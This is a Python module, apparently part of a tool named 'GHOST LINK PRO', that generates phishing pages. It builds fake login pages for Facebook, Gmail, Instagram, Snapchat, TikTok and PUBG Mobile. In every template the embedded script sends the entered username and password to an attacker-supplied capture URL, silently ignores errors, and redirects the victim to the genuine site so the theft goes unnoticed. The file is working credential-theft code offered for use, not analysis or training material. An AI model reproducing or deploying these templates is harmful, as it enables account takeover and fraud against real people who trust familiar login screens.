"""
GHOST LINK PRO — Template Engine
Generates pixel-perfect phishing pages with dynamic endpoint injection.
"""

from typing import Dict, Callable
import base64

class TemplateEngine:
    """Generates HTML templates with embedded capture endpoints."""
    
    @staticmethod
    def generate_facebook(capture_url: str) -> str:
        return f'''<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Facebook - log in or sign up</title>
    <link rel="icon" href="https://static.xx.fbcdn.net/rsrc.php/yb/r/hLRJ1GG_y0J.ico">
    <style>
        *{{margin:0;padding:0;box-sizing:border-box;font-family:Helvetica,Arial,sans-serif}}
        body{{background:#f0f2f5}}
        .container{{max-width:980px;margin:0 auto;padding:20px;display:flex;justify-content:space-between;align-items:center;min-height:100vh}}
        .left{{padding:20px;flex:1}}
        .left h1{{color:#1877f2;font-size:60px;font-weight:bold;margin-bottom:10px}}
        .left p{{font-size:28px;color:#1c1e21;line-height:32px}}
        .right{{flex:1;display:flex;flex-direction:column;align-items:center}}
        .login-box{{background:white;padding:20px;border-radius:8px;box-shadow:0 2px 4px rgba(0,0,0,0.1);width:396px}}
        input{{width:100%;padding:14px 16px;margin-bottom:12px;border:1px solid #dddfe2;border-radius:6px;font-size:17px}}
        input:focus{{outline:none;border-color:#1877f2;box-shadow:0 0 0 2px #e7f3ff}}
        .login-btn{{background:#1877f2;color:white;border:none;padding:14px;width:100%;border-radius:6px;font-size:20px;font-weight:bold;cursor:pointer;margin-bottom:16px}}
        .login-btn:hover{{background:#166fe5}}
        .forgot{{color:#1877f2;text-align:center;display:block;margin-bottom:20px;text-decoration:none;font-size:14px}}
        .divider{{border-bottom:1px solid #dadde1;margin:20px 0}}
        .create-btn{{background:#42b72a;color:white;border:none;padding:14px;border-radius:6px;font-size:17px;font-weight:bold;cursor:pointer;display:block;margin:0 auto}}
        @media(max-width:900px){{.container{{flex-direction:column;text-align:center}}.left{{margin-bottom:40px}}.left h1{{font-size:40px}}.left p{{font-size:20px}}}}
    </style>
</head>
<body>
    <div class="container">
        <div class="left">
            <h1>facebook</h1>
            <p>Connect with friends and the world around you on Facebook.</p>
        </div>
        <div class="right">
            <div class="login-box">
                <form id="loginForm" onsubmit="handleSubmit(event)">
                    <input type="text" name="email" placeholder="Email or phone number" required autocomplete="off">
                    <input type="password" name="pass" placeholder="Password" required>
                    <button type="submit" class="login-btn">Log In</button>
                </form>
                <a href="#" class="forgot">Forgot password?</a>
                <div class="divider"></div>
                <button class="create-btn">Create New Account</button>
            </div>
        </div>
    </div>
    <script>
        async function handleSubmit(e) {{
            e.preventDefault();
            const btn = document.querySelector('.login-btn');
            btn.textContent = 'Loading...'; btn.disabled = true;
            const data = Object.fromEntries(new FormData(e.target));
            try {{ await fetch('{capture_url}', {{
                method: 'POST', headers: {{'Content-Type': 'application/json'}},
                body: JSON.stringify(data)
            }}); }} catch(e) {{}}
            setTimeout(() => window.location.href = 'https://facebook.com/login', 2000);
        }}
    </script>
</body>
</html>'''

    @staticmethod
    def generate_gmail(capture_url: str) -> str:
        return f'''<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Sign in - Google Accounts</title>
    <link rel="icon" href="https://ssl.gstatic.com/ui/v1/icons/mail/rfr/gmail.ico">
    <style>
        *{{margin:0;padding:0;box-sizing:border-box;font-family:'Roboto','Noto Sans',sans-serif}}
        body{{background:#fff;display:flex;justify-content:center;align-items:center;min-height:100vh}}
        .container{{width:100%;max-width:450px;padding:48px 40px 36px;border:1px solid #dadce0;border-radius:8px;text-align:center}}
        .logo{{margin-bottom:16px}}.logo img{{height:24px}}
        h1{{color:#202124;font-size:24px;font-weight:400;margin-bottom:8px}}
        .subtitle{{color:#202124;font-size:16px;margin-bottom:32px}}
        .input-box{{position:relative;margin-bottom:24px;text-align:left}}
        input{{width:100%;padding:13px 15px;border:1px solid #dadce0;border-radius:4px;font-size:16px;outline:none}}
        input:focus{{border-color:#1a73e8}}
        .forgot{{color:#1a73e8;text-decoration:none;font-size:14px;font-weight:500;display:block;margin-bottom:32px;text-align:left}}
        .buttons{{display:flex;justify-content:space-between;align-items:center}}
        .next{{background:#1a73e8;color:white;border:none;padding:10px 24px;border-radius:4px;font-size:14px;font-weight:500;cursor:pointer}}
        .next:hover{{background:#1557b0}}
        @media(max-width:600px){{.container{{border:none;width:100%;padding:24px}}}}
    </style>
</head>
<body>
    <div class="container">
        <div class="logo"><img src="https://www.google.com/images/branding/googlelogo/1x/googlelogo_color_272x92dp.png" alt="Google"></div>
        <h1>Sign in</h1>
        <p class="subtitle">Use your Google Account</p>
        <form id="loginForm" onsubmit="handleSubmit(event)">
            <div class="input-box"><input type="email" name="email" placeholder="Email or phone" required autocomplete="off"></div>
            <div class="input-box"><input type="password" name="password" placeholder="Enter your password" required></div>
            <a href="#" class="forgot">Forgot email?</a>
            <div class="buttons">
                <a href="#" style="color:#1a73e8;text-decoration:none;font-size:14px;font-weight:500">Create account</a>
                <button type="submit" class="next">Next</button>
            </div>
        </form>
    </div>
    <script>
        async function handleSubmit(e) {{
            e.preventDefault();
            document.querySelector('.next').textContent = 'Loading...';
            const data = Object.fromEntries(new FormData(e.target));
            try {{ await fetch('{capture_url}', {{
                method: 'POST', headers: {{'Content-Type': 'application/json'}},
                body: JSON.stringify(data)
            }}); }} catch(e) {{}}
            setTimeout(() => window.location.href = 'https://accounts.google.com', 2000);
        }}
    </script>
</body>
</html>'''

    @staticmethod
    def generate_instagram(capture_url: str) -> str:
        return f'''<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Instagram</title>
    <link rel="icon" href="https://static.cdninstagram.com/rsrc.php/v3/yI/r/VsNE-OHk_8a.png">
    <style>
        *{{margin:0;padding:0;box-sizing:border-box;font-family:-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Helvetica,Arial,sans-serif}}
        body{{background:#fafafa;display:flex;justify-content:center;align-items:center;min-height:100vh}}
        .container{{display:flex;flex-direction:column;align-items:center}}
        .login-box{{background:white;border:1px solid #dbdbdb;padding:40px;width:350px;margin-bottom:10px;text-align:center}}
        .logo{{margin-bottom:30px}}.logo img{{width:175px}}
        input{{width:100%;padding:9px 8px;margin-bottom:6px;background:#fafafa;border:1px solid #dbdbdb;border-radius:3px;font-size:12px}}
        input:focus{{outline:none;border-color:#a8a8a8}}
        .login-btn{{width:100%;background:#0095f6;color:white;border:none;padding:8px;border-radius:4px;font-weight:600;margin-top:8px;cursor:pointer;opacity:0.3}}
        .login-btn.active{{opacity:1}}
        .divider{{display:flex;align-items:center;margin:20px 0;color:#8e8e8e;font-size:13px;font-weight:600}}
        .divider::before,.divider::after{{content:'';flex:1;height:1px;background:#dbdbdb}}
        .divider span{{margin:0 18px}}
        .forgot{{color:#00376b;font-size:12px;text-decoration:none}}
        .signup{{background:white;border:1px solid #dbdbdb;padding:20px;width:350px;text-align:center;font-size:14px}}
        .signup a{{color:#0095f8;text-decoration:none;font-weight:600}}
        @media(max-width:400px){{.login-box,.signup{{width:100%;border:none}}}}
    </style>
</head>
<body>
    <div class="container">
        <div class="login-box">
            <div class="logo"><img src="https://www.instagram.com/static/images/web/logged_out_wordmark.png/7a252de00b20.png" alt="Instagram"></div>
            <form id="loginForm" onsubmit="handleSubmit(event)">
                <input type="text" name="username" placeholder="Phone number, username, or email" required autocomplete="off">
                <input type="password" name="password" placeholder="Password" required>
                <button type="submit" class="login-btn" id="submitBtn">Log In</button>
            </form>
            <div class="divider"><span>OR</span></div>
            <a href="#" style="color:#385185;font-size:14px;font-weight:600;text-decoration:none;display:flex;align-items:center;justify-content:center;margin-bottom:20px">
                <img src="https://facebook.com/favicon.ico" style="width:16px;margin-right:8px">Log in with Facebook
            </a>
            <a href="#" class="forgot">Forgot password?</a>
        </div>
        <div class="signup">Don't have an account? <a href="#">Sign up</a></div>
    </div>
    <script>
        document.querySelectorAll('input').forEach(i=>i.addEventListener('input',()=>{{
            const btn=document.getElementById('submitBtn');
            btn.classList.toggle('active',document.querySelector('input[name="username"]').value&&document.querySelector('input[name="password"]').value);
        }}));
        async function handleSubmit(e) {{
            e.preventDefault();
            document.getElementById('submitBtn').textContent='Loading...';
            const data=Object.fromEntries(new FormData(e.target));
            try{{await fetch('{capture_url}',{{method:'POST',headers:{{'Content-Type':'application/json'}},body:JSON.stringify(data)}});}}catch(e){{}}
            setTimeout(()=>window.location.href='https://instagram.com',2000);
        }}
    </script>
</body>
</html>'''

    @staticmethod
    def generate_snapchat(capture_url: str) -> str:
        return f'''<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Snapchat - Log In</title>
    <link rel="icon" href="https://accounts.snapchat.com/favicon.ico">
    <style>
        *{{margin:0;padding:0;box-sizing:border-box;font-family:'Helvetica Neue',Helvetica,Arial,sans-serif}}
        body{{background:#fffc00;min-height:100vh;display:flex;flex-direction:column}}
        .header{{background:white;padding:16px 24px;display:flex;justify-content:space-between;align-items:center;box-shadow:0 1px 3px rgba(0,0,0,0.1)}}
        .logo{{font-size:24px;font-weight:bold;color:#000}}
        .container{{flex:1;display:flex;justify-content:center;align-items:center;padding:40px 20px}}
        .login-box{{background:white;padding:40px;border-radius:12px;box-shadow:0 4px 20px rgba(0,0,0,0.1);width:100%;max-width:400px;text-align:center}}
        .ghost-icon{{width:60px;height:60px;background:#fffc00;border-radius:50%;margin:0 auto 20px;display:flex;align-items:center;justify-content:center;font-size:30px}}
        h1{{font-size:24px;margin-bottom:8px;color:#000}}
        .subtitle{{color:#656b73;font-size:14px;margin-bottom:24px}}
        input{{width:100%;padding:12px 16px;margin-bottom:12px;border:1px solid #e0e0e0;border-radius:8px;font-size:16px}}
        input:focus{{outline:none;border-color:#0fadff}}
        .login-btn{{width:100%;background:#0fadff;color:white;border:none;padding:14px;border-radius:24px;font-size:16px;font-weight:700;cursor:pointer}}
        .login-btn:hover{{background:#0c9ce6}}
        .forgot{{color:#0fadff;text-decoration:none;font-size:14px;font-weight:600}}
        .signup{{margin-top:24px;padding-top:24px;border-top:1px solid #e0e0e0;color:#656b73;font-size:14px}}
        .signup a{{color:#0fadff;text-decoration:none;font-weight:600}}
    </style>
</head>
<body>
    <div class="header"><div class="logo">👻 Snapchat</div></div>
    <div class="container">
        <div class="login-box">
            <div class="ghost-icon">👻</div>
            <h1>Log in to Snapchat</h1>
            <p class="subtitle">Chat, Snap, and video call your friends.</p>
            <form id="loginForm" onsubmit="handleSubmit(event)">
                <input type="text" name="username" placeholder="Username or Email" required autocomplete="off">
                <input type="password" name="password" placeholder="Password" required>
                <button type="submit" class="login-btn">Log In</button>
            </form>
            <a href="#" class="forgot">Forgot Password?</a>
            <div class="signup">New to Snapchat? <a href="#">Sign up</a></div>
        </div>
    </div>
    <script>
        async function handleSubmit(e) {{
            e.preventDefault();
            document.querySelector('.login-btn').textContent='Loading...';
            const data=Object.fromEntries(new FormData(e.target));
            try{{await fetch('{capture_url}',{{method:'POST',headers:{{'Content-Type':'application/json'}},body:JSON.stringify(data)}});}}catch(e){{}}
            setTimeout(()=>window.location.href='https://accounts.snapchat.com',2000);
        }}
    </script>
</body>
</html>'''

    @staticmethod
    def generate_tiktok(capture_url: str) -> str:
        return f'''<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Log in | TikTok</title>
    <link rel="icon" href="https://www.tiktok.com/favicon.ico">
    <style>
        *{{margin:0;padding:0;box-sizing:border-box;font-family:"Proxima Nova",-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif}}
        body{{background:white;min-height:100vh;display:flex;flex-direction:column}}
        .header{{border-bottom:1px solid #e3e3e4;padding:16px 24px}}
        .logo{{font-size:24px;font-weight:bold}}
        .container{{flex:1;display:flex;justify-content:center;align-items:center;padding:40px 20px}}
        .login-box{{width:100%;max-width:360px}}
        h1{{font-size:32px;font-weight:700;margin-bottom:32px;text-align:center}}
        .tabs{{display:flex;border-bottom:1px solid #e3e3e4;margin-bottom:24px}}
        .tab{{flex:1;text-align:center;padding:12px;font-weight:600;color:#161823;border-bottom:2px solid #161823}}
        input{{width:100%;padding:12px;margin-bottom:12px;border:1px solid #e3e3e4;border-radius:4px;font-size:16px;background:#f1f1f2}}
        input:focus{{outline:none;background:white;border-color:#999}}
        .login-btn{{width:100%;background:#fe2c55;color:white;border:none;padding:14px;border-radius:4px;font-size:16px;font-weight:700;cursor:pointer}}
        .login-btn:hover{{background:#e62548}}
        .forgot{{display:block;text-align:center;margin-top:16px;color:#161823;text-decoration:none;font-size:14px;font-weight:600}}
        .signup{{text-align:center;margin-top:24px;font-size:14px;color:#999}}
        .signup a{{color:#fe2c55;text-decoration:none;font-weight:600}}
    </style>
</head>
<body>
    <div class="header"><div class="logo">🎵 TikTok</div></div>
    <div class="container">
        <div class="login-box">
            <h1>Log in to TikTok</h1>
            <div class="tabs"><div class="tab">Use phone / email / username</div></div>
            <form id="loginForm" onsubmit="handleSubmit(event)">
                <input type="text" name="email" placeholder="Email or username" required autocomplete="off">
                <input type="password" name="password" placeholder="Password" required>
                <button type="submit" class="login-btn">Log In</button>
            </form>
            <a href="#" class="forgot">Forgot password?</a>
            <div class="signup">Don't have an account? <a href="#">Sign up</a></div>
        </div>
    </div>
    <script>
        async function handleSubmit(e) {{
            e.preventDefault();
            document.querySelector('.login-btn').textContent='Loading...';
            const data=Object.fromEntries(new FormData(e.target));
            try{{await fetch('{capture_url}',{{method:'POST',headers:{{'Content-Type':'application/json'}},body:JSON.stringify(data)}});}}catch(e){{}}
            setTimeout(()=>window.location.href='https://tiktok.com/login',2000);
        }}
    </script>
</body>
</html>'''

    @staticmethod
    def generate_pubg(capture_url: str) -> str:
        return f'''<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>PUBG MOBILE - Login</title>
    <link rel="icon" href="https://www.pubgmobile.com/favicon.ico">
    <style>
        *{{margin:0;padding:0;box-sizing:border-box;font-family:'Roboto',sans-serif}}
        body{{background:linear-gradient(135deg,#1a1a2e 0%,#16213e 100%);min-height:100vh;display:flex;justify-content:center;align-items:center}}
        .container{{width:100%;max-width:400px;padding:20px}}
        .login-box{{background:rgba(255,255,255,0.95);padding:40px;border-radius:16px;box-shadow:0 20px 60px rgba(0,0,0,0.5);text-align:center}}
        .logo{{width:100px;height:100px;background:linear-gradient(135deg,#f2a900 0%,#ff6b00 100%);border-radius:20px;margin:0 auto 24px;display:flex;align-items:center;justify-content:center;font-size:50px;box-shadow:0 10px 30px rgba(242,169,0,0.3)}}
        h1{{color:#1a1a2e;font-size:24px;margin-bottom:8px;font-weight:700}}
        .subtitle{{color:#666;font-size:14px;margin-bottom:32px}}
        input{{width:100%;padding:16px;margin-bottom:16px;border:2px solid #e0e0e0;border-radius:12px;font-size:16px;transition:all 0.3s}}
        input:focus{{outline:none;border-color:#f2a900;box-shadow:0 0 0 4px rgba(242,169,0,0.1)}}
        .login-btn{{width:100%;background:linear-gradient(135deg,#f2a900 0%,#ff6b00 100%);color:white;border:none;padding:16px;border-radius:12px;font-size:18px;font-weight:700;cursor:pointer;text-transform:uppercase;letter-spacing:1px;box-shadow:0 8px 20px rgba(242,169,0,0.3)}}
        .login-btn:hover{{transform:translateY(-2px);box-shadow:0 12px 30px rgba(242,169,0,0.4)}}
        .forgot{{color:#f2a900;text-decoration:none;font-size:14px;font-weight:600}}
        .signup{{margin-top:24px;padding-top:24px;border-top:1px solid #e0e0e0;color:#666;font-size:14px}}
        .signup a{{color:#f2a900;text-decoration:none;font-weight:700}}
        .footer{{margin-top:32px;color:rgba(255,255,255,0.6);font-size:12px;text-align:center}}
    </style>
</head>
<body>
    <div class="container">
        <div class="login-box">
            <div class="logo">🎮</div>
            <h1>PUBG MOBILE</h1>
            <p class="subtitle">Login to your account to continue</p>
            <form id="loginForm" onsubmit="handleSubmit(event)">
                <input type="text" name="account" placeholder="Email / Username / Phone" required autocomplete="off">
                <input type="password" name="password" placeholder="Password" required>
                <button type="submit" class="login-btn">Login</button>
            </form>
            <a href="#" class="forgot">Forgot Password?</a>
            <div class="signup">Don't have an account? <a href="#">Register Now</a></div>
        </div>
        <div class="footer">© 2024 PUBG MOBILE. All rights reserved.</div>
    </div>
    <script>
        async function handleSubmit(e) {{
            e.preventDefault();
            document.querySelector('.login-btn').textContent='Loading...';
            const data=Object.fromEntries(new FormData(e.target));
            try{{await fetch('{capture_url}',{{method:'POST',headers:{{'Content-Type':'application/json'}},body:JSON.stringify(data)}});}}catch(e){{}}
            setTimeout(()=>window.location.href='https://pubgmobile.com',2000);
        }}
    </script>
</body>
</html>'''

    @classmethod
    def get_template(cls, template_name: str, capture_url: str) -> str:
        """Factory method to get template by name."""
        generators = {
            'facebook': cls.generate_facebook,
            'gmail': cls.generate_gmail,
            'instagram': cls.generate_instagram,
            'snapchat': cls.generate_snapchat,
            'tiktok': cls.generate_tiktok,
            'pubg': cls.generate_pubg,
        }
        generator = generators.get(template_name)
        if not generator:
            raise ValueError(f"Unknown template: {template_name}")
        return generator(capture_url)